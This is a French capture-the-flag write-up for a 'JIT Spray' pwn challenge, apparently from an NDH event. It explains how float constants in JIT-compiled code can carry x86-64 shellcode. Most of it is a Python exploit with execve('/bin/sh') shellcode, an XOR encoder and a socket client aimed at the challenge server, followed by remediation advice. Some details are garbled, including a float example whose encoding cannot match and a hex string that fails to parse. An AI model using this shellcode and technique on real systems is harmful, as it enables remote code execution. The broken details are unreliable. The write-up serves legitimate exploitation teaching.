# JIT Spray

| Champ | Valeur |
|-------|--------|
| **Catégorie** | PWN avancé |
| **Points** | 500 |
| **Difficulté** | INSANE |
| **Auteur** | 610s |

## Description

Compilateur JIT qui reçoit des expressions arithmétiques. Certaines **valeurs flottantes IEEE-754** encodent des bytes formant un **shellcode valide** dans la région JIT exécutable. Soumettre le float ad hoc déclenche l'exécution du shellcode.

## Concept clé

**JIT Spray** : technique qui exploite le fait que les compilateurs JIT embarquent les constantes littérales (entiers, flottants) directement dans le code machine généré. Si une constante 64-bit correspond à des instructions x86-64 valides, et que la zone JIT est à la fois exécutable et prévisible, on peut y injecter un shellcode.

**Exemple** :
- Float `3.1337e-321` (encodage IEEE-754 : `0x9090909090c03148`) ≡ `NOP NOP NOP NOP NOP NOP xor rax, rax`

La technique consiste à trouver des flottants dont la représentation binaire forme du shellcode, puis à les soumettre au JIT.

## Reconnaissance

```bash
nc ctf.ndh.local <PORT>
# Envoyer : "1 + 2"
# → Bytecode émis (hex)
# Envoyer : "3.14"
# → Bytecode différent, contient les bytes IEEE-754 du float

# Observer le pattern :
# 1 + 2 → 48 c7 c0 01 00 00 00 48 c7 c1 02 00 00 00 48 01 c8 c3
#   (mov rax, 1; mov rcx, 2; add rax, rcx; ret)
# 3.14  → 48 b8 1f 85 eb 51 b8 1e 09 40 c3
#   (mov rax, 0x400091b851eb851f; ret)  ← les bytes du float IEEE-754 !
```

## Exploitation

```python
#!/usr/bin/env python3
"""
Exploit - JIT Spray (NDH CTF)
Trouver un float dont les bytes IEEE-754 forment un shellcode.
"""

import struct
import socket
import re

HOST, PORT = 'ctf.ndh.local', 1337

# --- Objectif : exécuter open("flag.txt") + sendfile(1, fd, 0, 4096) ---
# Sous-objectif : trouver des flottants dont les bytes forment du shellcode x86-64

def float_to_bytes(f: float) -> bytes:
    return struct.pack('<d', f)   # IEEE-754 double precision, little-endian

def bytes_to_float(b: bytes) -> float:
    return struct.unpack('<d', b)[0]

def is_valid_float(b: bytes) -> bool:
    """Vérifier que les bytes forment un float non-NaN, non-Inf."""
    f = bytes_to_float(b)
    import math
    return not (math.isnan(f) or math.isinf(f))

# --- Stratégie 1 : NOP sled vers shellcode ---
# Trouver des floats dont les bytes contiennent 0x90 (NOP)
# et les enchaîner pour créer un NOP sled + shellcode court

# Shellcode cible : execve("/bin/sh", NULL, NULL)
# 48 31 d2 → xor rdx, rdx
# 48 bb 2f 62 69 6e 2f 73 68 00 → mov rbx, "/bin/sh\0"
# 53 → push rbx
# 48 89 e7 → mov rdi, rsp
# 48 31 f6 → xor rsi, rsi
# b8 3b 00 00 00 → mov eax, 59 (execve)
# 0f 05 → syscall

TARGET_SHELLCODE = bytes.fromhex(
    "4831d2"               # xor rdx, rdx
    "48bb2f62696e2f736800"  # mov rbx, '/bin/sh\0'
    "5348 89e7"            # push rbx; mov rdi, rsp
    "4831f6"               # xor rsi, rsi
    "b83b000000"           # mov eax, 59
    "0f05"                 # syscall
)

# --- Stratégie 2 : floats avec shellcode encodé directement ---
# Chaque float double (8 bytes) = 8 bytes de shellcode
# Trouver des floats valides dont les 8 bytes = partie du shellcode

def find_float_for_bytes(target_8bytes: bytes) -> float | None:
    """Trouver un float valide dont la représentation IEEE-754 = target_8bytes."""
    if len(target_8bytes) != 8:
        return None
    if not is_valid_float(target_8bytes):
        return None
    return bytes_to_float(target_8bytes)

# Découper le shellcode en blocs de 8 bytes et chercher des floats
chunks = [TARGET_SHELLCODE[i:i+8].ljust(8, b'\x90')
          for i in range(0, len(TARGET_SHELLCODE), 8)]

floats_found = []
for chunk in chunks:
    f = find_float_for_bytes(chunk)
    if f is not None:
        floats_found.append(f)
        print(f"[+] Float trouvé : {f} → {chunk.hex()}")
    else:
        print(f"[-] Chunk {chunk.hex()} → pas de float valide (NaN/Inf)")
        # Alternative : utiliser un XOR mask ou un encodeur

# --- Stratégie 3 : JIT Spray classique avec XOR mask ---
# Technique : XOR chaque bloc avec une constante puis XOR dans le code
# Pour éviter les NaN/Inf

XOR_MASK = 0x9090909090909090   # NOP bytes

def encode_chunk(chunk_bytes: bytes, mask: int = XOR_MASK) -> float:
    """Encoder un bloc de 8 bytes avec un XOR mask pour obtenir un float valide."""
    val = int.from_bytes(chunk_bytes.ljust(8, b'\x90'), 'little')
    encoded_val = val ^ mask
    encoded_bytes = encoded_val.to_bytes(8, 'little')
    # Le JIT devra XOR le float avec le même mask pour reconstituer le shellcode
    return bytes_to_float(encoded_bytes)

# --- Envoi au serveur ---
def send_expr(s, expr: str) -> str:
    s.send((expr + '\n').encode())
    return s.recv(65536).decode()

with socket.create_connection((HOST, PORT)) as s:
    # Tester l'injection simple
    print("[*] Test : '1 + 2'")
    resp = send_expr(s, '1 + 2')
    print(f"Bytecode : {resp[:60]}")

    # Envoyer un float "magique"
    # Exemple : float dont les bytes IEEE-754 = NOPs + syscall
    magic_bytes = b'\x90\x90\x90\x90\x0f\x05\x90\xc3'   # NOP×4; syscall; NOP; ret
    if is_valid_float(magic_bytes):
        magic_float = bytes_to_float(magic_bytes)
        print(f"\n[*] Float magique : {magic_float}")
        resp = send_expr(s, str(magic_float))
        print(f"Réponse : {resp}")
    else:
        print("[-] magic_bytes → NaN, chercher une alternative")

    # Chercher un float avec opcodes exec()
    # Brute-force sur les premiers bytes du shellcode
    for i in range(0, 2**32, 1337):
        b = struct.pack('<d', float(i))
        if b[2:4] == b'\x0f\x05':  # syscall au milieu
            print(f"[+] Candidat avec syscall : {float(i)} → {b.hex()}")
            break
```

## Remédiation

| Problème | Solution |
|----------|----------|
| Zone JIT W+X | Mapper le buffer JIT en écriture seule d'abord (`mmap(PROT_WRITE)`), puis `mprotect(PROT_EXEC)` après compilation - jamais W+X simultanément |
| Constantes embarquées | Chiffrer ou masquer les constantes dans le code JIT pour éviter l'injection directe |
| Pas de CFI | Ajouter des vérifications d'intégrité du flux de contrôle (CFI) dans le JIT |

## Outils utilisés

- Python 3 (`struct`, `socket`)
- script de calcul IEEE-754
- `pwntools` (asm)

## Flag

```text
NDH{...}
```
